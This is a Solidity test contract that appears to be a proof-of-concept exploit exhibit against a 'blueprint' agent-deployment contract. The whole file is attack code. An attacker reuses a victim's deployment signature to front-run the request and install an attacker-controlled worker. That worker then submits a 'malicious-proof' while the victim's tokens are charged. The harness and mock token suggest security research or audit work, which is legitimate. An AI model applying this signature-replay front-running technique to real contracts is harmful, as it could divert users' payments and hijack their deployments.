// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_225_L11_r1 is ExhibitHarness {
    address private victim;
    address private attacker;
    address private attackerWorker;

    bytes32 private constant PROJECT_ID = bytes32(uint256(0x123456789));
    string private constant PROPOSAL = "base64Proposal";
    string private constant SERVER_URL = "app.crestal.network";
    uint256 private constant COST = 100e18;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);

        victim = vm.addr(0xA11CE);
        attacker = address(0xB0B);
        attackerWorker = address(0xCAFE);

        _victim(victim);
        _attacker(attacker);
        _attacker(attackerWorker);
        _protocol(address(blueprint));

        _setupPayment();
        _fundVictim();

        bytes memory sig = _signVictim();

        vm.prank(attacker);
        bytes32 requestID = blueprint.createAgentWithTokenWithSig(
            PROJECT_ID, PROPOSAL, attackerWorker, SERVER_URL, address(mockToken), sig
        );

        (, address deployWorker) = blueprint.requestDeploymentStatus(requestID);
        assertEq(deployWorker, attackerWorker, "worker not captured");

        vm.prank(attackerWorker);
        blueprint.submitProofOfDeployment(PROJECT_ID, requestID, "malicious-proof");
        assertEq(blueprint.getDeploymentProof(requestID), "malicious-proof", "proof not captured");

        assertEq(mockToken.balanceOf(victim), 1000e18 - COST, "victim not charged");
    }

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);
    }

    function _fundVictim() private {
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _signVictim() private returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(PROJECT_ID, PROPOSAL, SERVER_URL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        return abi.encodePacked(r, s, v);
    }
}
